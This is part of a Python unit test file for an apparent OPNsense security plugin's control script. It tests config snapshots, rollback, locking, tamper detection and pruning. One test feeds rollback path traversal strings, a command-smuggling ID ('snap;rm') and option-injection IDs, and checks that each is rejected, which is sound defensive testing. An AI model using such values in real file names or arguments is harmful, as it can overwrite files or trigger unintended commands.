            self.assertTrue(checks._check_feeds_and_yarc(Path(tmp), False)["ok"])
            config = Path(tmp) / "karamazov.json"
            for parts, modules, wanted in (({"core", "av"}, {}, True), ({"core"}, {}, False), ({"core", "av"}, {"antivirus": False}, False)):
                config.write_text(json.dumps({"general": {"enabled": True, "modules": modules}}), encoding="utf-8")
                with patch("karamazovctl.installed_components", return_value=parts):
                    self.assertEqual(checks._scanning_wanted(config), wanted, parts)

    def test_a_failed_action_still_gives_its_answer(self) -> None:
        import configparser  # noqa: PLC0415

        actions = configparser.RawConfigParser(strict=True, delimiters=(":",))
        actions.read_string((SCRIPTS_DIR.parents[2] / "service" / "conf" / "actions.d" / "actions_karamazov.conf").read_text(encoding="utf-8"))
        # Without errors:no OPNsense puts "Execute error" in the place of what a program printed before it ended with 1.
        for name in actions.sections():
            if actions[name]["type"] == "script_output":
                self.assertEqual(actions[name].get("errors"), "no", name)

    def test_overlapping_restore_does_not_interleave_files(self) -> None:
        ctl = _load_module("karamazovctl_restore_lock", SCRIPTS_DIR / "karamazovctl.py")
        with tempfile.TemporaryDirectory() as tmp:
            cfg, snaps = Path(tmp) / "config", Path(tmp) / "snapshots"
            cfg.mkdir()
            target = cfg / "custom.yar"
            target.write_bytes(b"first")
            first = ctl.create_snapshot(cfg, snaps)["snapshot_id"]
            target.write_bytes(b"second")
            second = ctl.create_snapshot(cfg, snaps)["snapshot_id"]
            write = ctl._atomic_write_bytes
            nested = []

            def overlap(*args, **kwargs):
                if not nested:
                    nested.append(None)
                    nested[0] = ctl.rollback_snapshot(second, cfg, snaps)
                return write(*args, **kwargs)

            with patch.object(ctl, "_atomic_write_bytes", side_effect=overlap):
                self.assertTrue(ctl.rollback_snapshot(first, cfg, snaps)["ok"])
            self.assertFalse(nested[0]["ok"])
            self.assertTrue(ctl.rollback_snapshot(second, cfg, snaps)["ok"])

    def test_restores_from_different_snapshot_dirs_share_one_lock(self) -> None:
        # The lock guards the config dir being written, not the snapshot store read.
        ctl = _load_module("karamazovctl_restore_lock_dirs", SCRIPTS_DIR / "karamazovctl.py")
        with tempfile.TemporaryDirectory() as tmp:
            cfg = Path(tmp) / "config"
            snaps_a, snaps_b = Path(tmp) / "snapshots-a", Path(tmp) / "snapshots-b"
            cfg.mkdir()
            target = cfg / "custom.yar"
            target.write_bytes(b"first")
            first = ctl.create_snapshot(cfg, snaps_a)["snapshot_id"]
            target.write_bytes(b"second")
            second = ctl.create_snapshot(cfg, snaps_b)["snapshot_id"]
            write = ctl._atomic_write_bytes
            nested = []

            def overlap(*args, **kwargs):
                if not nested:
                    nested.append(None)
                    nested[0] = ctl.rollback_snapshot(second, cfg, snaps_b)
                return write(*args, **kwargs)

            with patch.object(ctl, "_atomic_write_bytes", side_effect=overlap):
                self.assertTrue(ctl.rollback_snapshot(first, cfg, snaps_a)["ok"])
            self.assertFalse(nested[0]["ok"])
            self.assertEqual(target.read_bytes(), b"first")
            self.assertEqual(sorted(p.name for p in cfg.iterdir()), ["custom.yar"])

    def test_snapshot_cannot_replace_current_site_protections(self) -> None:
        ctl = _load_module("karamazovctl_site_protection", SCRIPTS_DIR / "karamazovctl.py")
        with tempfile.TemporaryDirectory() as tmp:
            cfg, snaps = Path(tmp) / "config", Path(tmp) / "snapshots"
            cfg.mkdir()
            rules = cfg / "custom.yar"
            nets = cfg / "protected-nets.conf"
            rules.write_bytes(b"old")
            nets.write_bytes(b"192.0.2.0/30\n")
            sid = ctl.create_snapshot(cfg, snaps)["snapshot_id"]
            rules.write_bytes(b"current")
            nets.write_bytes(b"192.0.2.0/30\n198.51.100.0/28\n")
            self.assertFalse(ctl.rollback_snapshot(sid, cfg, snaps)["ok"])
            self.assertEqual(rules.read_bytes(), b"current")
            self.assertIn(b"198.51.100.0/28", nets.read_bytes())

    def test_06_config_snapshots_rollback_tamper_traversal_and_pruning(self) -> None:
        karamazovctl = _load_module("karamazovctl_r2_snap_mod", SCRIPTS_DIR / "karamazovctl.py")
        actions_txt = self.ACTIONS_CONF.read_text(encoding="utf-8")
        for sec in ("[policy.snapshot]", "[policy.listsnapshots]", "[policy.rollback]", "parameters:rollback --to=%s"):
            self.assertIn(sec, actions_txt)

        with tempfile.TemporaryDirectory() as tmpdir:
            tmp = Path(tmpdir)
            cfg_dir = tmp / "etc_karamazov"
            snaps_dir = tmp / "snapshots"
            rc_dir = tmp / "rc.conf.d"
            cfg_dir.mkdir()

            orig_karamazov = json.dumps(
                {
                    "general": {"enabled": True, "mode": "monitor", "memoryCapMb": 4096},
                    "zones": {"LAB": "enforce", "SERVERS": "monitor", "DMZ": "monitor"},
                    "inspection": {"clamdMode": "local", "enableLabIcapMitm": False},
                }
            )
            orig_dpi = "alert | * | * | * | * | * | 10\n"
            orig_yar = 'rule Snap_Test {\n  strings:\n    $a = "SNAP_MARKER"\n  condition:\n    $a\n}\n'
            orig_prot = "127.0.0.0/8\n192.0.2.0/30\n"
            orig_pf = 'table <karamazov_ban> persist\n'

            (cfg_dir / "karamazov.json").write_text(orig_karamazov, encoding="utf-8")
            (cfg_dir / "dpi-policy.conf").write_text(orig_dpi, encoding="utf-8")
            (cfg_dir / "custom.yar").write_text(orig_yar, encoding="utf-8")
            (cfg_dir / "protected-nets.conf").write_text(orig_prot, encoding="utf-8")
            (cfg_dir / "pf-karamazov.conf").write_text(orig_pf, encoding="utf-8")

            # 1. Create snapshot
            buf = io.StringIO()
            with patch("sys.stdout", buf):
                rc_snap = karamazovctl.main(
                    ["snapshot", "--name", "baseline", "--config-dir", str(cfg_dir), "--snapshots-dir", str(snaps_dir)]
                )
            self.assertEqual(rc_snap, 0, buf.getvalue())
            snap_out = json.loads(buf.getvalue())
            self.assertTrue(snap_out["ok"])
            snap_id = snap_out["snapshot_id"]
            self.assertEqual(sorted(snap_out["files"]), sorted(karamazovctl.SNAPSHOT_FILES))

            # 2. Modify active configs, then rollback and confirm exact atomic restore
            (cfg_dir / "karamazov.json").write_text('{"general":{"enabled":false,"mode":"enforce"}}', encoding="utf-8")
            (cfg_dir / "custom.yar").write_text("/* modified */\n", encoding="utf-8")

            buf_rb = io.StringIO()
            with patch("sys.stdout", buf_rb):
                rc_rb = karamazovctl.main(
                    ["rollback", "--to", snap_id, "--config-dir", str(cfg_dir), "--snapshots-dir", str(snaps_dir)]
                )
            self.assertEqual(rc_rb, 0, buf_rb.getvalue())
            self.assertTrue(json.loads(buf_rb.getvalue())["ok"])
            self.assertEqual((cfg_dir / "karamazov.json").read_text(encoding="utf-8"), orig_karamazov)
            self.assertEqual((cfg_dir / "custom.yar").read_text(encoding="utf-8"), orig_yar)

            # 3. Path traversal & leading-dash/dot rejection
            for bad_id in ("../escape", "..", "a..b", "foo/bar", r"foo\bar", "snap;rm", "-evil", ".hidden"):
                buf_bad = io.StringIO()
                with patch("sys.stdout", buf_bad):
                    rc_bad = karamazovctl.main(
                        ["rollback", "--to=" + bad_id, "--config-dir", str(cfg_dir), "--snapshots-dir", str(snaps_dir)]
                    )
                self.assertNotEqual(rc_bad, 0, f"Accepted unsafe snapshot ID {bad_id!r}")
                self.assertFalse(json.loads(buf_bad.getvalue())["ok"])

            for bad_label in ("-lead", ".dot", "../bad"):
                bad_snap_res = karamazovctl.create_snapshot(
                    config_dir=cfg_dir, snapshots_dir=snaps_dir, name=bad_label
                )
                self.assertFalse(bad_snap_res["ok"], f"Accepted unsafe snapshot label {bad_label!r}")

            # Non-directory config_dir must fail cleanly in rollback_snapshot
            not_a_dir = tmp / "regular_file_not_dir"
            not_a_dir.write_text("file", encoding="utf-8")
            nondir_res = karamazovctl.rollback_snapshot(
                snapshot_id=snap_id, config_dir=not_a_dir, snapshots_dir=snaps_dir
            )
            self.assertFalse(nondir_res["ok"])
            self.assertIn("not a directory", nondir_res["error"].lower())

            # 4. SHA-256 tamper rejection must leave active config untouched
            (cfg_dir / "dpi-policy.conf").write_text("allow | * | * | * | * | * | *\n", encoding="utf-8")
            (snaps_dir / snap_id / "pf-karamazov.conf").write_text("TAMPERED_PF_RULE\n", encoding="utf-8")
            buf_tamper = io.StringIO()
            with patch("sys.stdout", buf_tamper):
                rc_tamper = karamazovctl.main(
                    ["rollback", "--to", snap_id, "--config-dir", str(cfg_dir), "--snapshots-dir", str(snaps_dir)]
                )
            self.assertNotEqual(rc_tamper, 0)
            tamper_out = json.loads(buf_tamper.getvalue())
            self.assertFalse(tamper_out["ok"])
            self.assertIn("SHA-256 mismatch", tamper_out["error"])
            # Active file must NOT have been partially overwritten before tamper check failed
            self.assertEqual((cfg_dir / "dpi-policy.conf").read_text(encoding="utf-8"), "allow | * | * | * | * | * | *\n")
            # Restore dpi-policy.conf for subsequent checks
            (cfg_dir / "dpi-policy.conf").write_text(orig_dpi, encoding="utf-8")

            # 5. Max-20 snapshot retention pruning & newest-first list-snapshots
            snaps_prune_dir = tmp / "snapshots_prune"
            created_ids: list[str] = []
            for idx in range(22):
                res_s = karamazovctl.create_snapshot(
                    config_dir=cfg_dir,
                    snapshots_dir=snaps_prune_dir,
                    name=f"run{idx:02d}",
                )
                self.assertTrue(res_s["ok"], res_s)
                created_ids.append(res_s["snapshot_id"])

            buf_list = io.StringIO()
            with patch("sys.stdout", buf_list):
                rc_list = karamazovctl.main(["list-snapshots", "--snapshots-dir", str(snaps_prune_dir)])
            self.assertEqual(rc_list, 0)
            listed = json.loads(buf_list.getvalue())
            self.assertEqual(listed["count"], 20)
            listed_ids = [item["snapshot_id"] for item in listed["snapshots"]]
            # Oldest 2 pruned; newest is first
            self.assertNotIn(created_ids[0], listed_ids)
            self.assertNotIn(created_ids[1], listed_ids)
            self.assertEqual(listed_ids[0], created_ids[-1])
            self.assertEqual(listed_ids[-1], created_ids[2])

            # 6. Automatic best-effort snapshot before reconfigure
            snaps_reconf_dir = tmp / "snapshots_reconf"
            with patch.object(
                karamazovctl,
                "_service_cmd",
                side_effect=lambda action, svc: {"service": svc, "action": action, "returncode": 0, "stdout": "", "stderr": ""},
            ):
                buf_rec = io.StringIO()
                with patch("sys.stdout", buf_rec):
                    rc_rec = karamazovctl.main(
                        [
                            "reconfigure",
                            "--config",
                            str(cfg_dir / "karamazov.json"),
                            "--protected-nets",
                            str(cfg_dir / "protected-nets.conf"),
                            "--dpi-policy",
                            str(cfg_dir / "dpi-policy.conf"),
                            "--custom-yara",
                            str(cfg_dir / "custom.yar"),
                            "--snapshots-dir",
                            str(snaps_reconf_dir),
                            "--rc-conf-dir",
                            str(rc_dir),
                            "--custom-src",
                            str(cfg_dir / "custom"),
                            "--custom-out",
                            str(cfg_dir / "custom-out"),
                            "--local-rules",
                            str(cfg_dir / "karamazov-local.rules"),
                            "--enforcer-sock",
                            str(cfg_dir / "missing.sock"),
                        ]
                    )
            self.assertEqual(rc_rec, 0, buf_rec.getvalue())
            rec_out = json.loads(buf_rec.getvalue())
            self.assertTrue(rec_out["ok"])
            self.assertTrue(rec_out["snapshot_id"])
            self.assertIn("pre-reconfigure", rec_out["snapshot_id"])
            self.assertEqual(karamazovctl.list_snapshots(snaps_reconf_dir)["count"], 1)



if __name__ == "__main__":
    unittest.main()
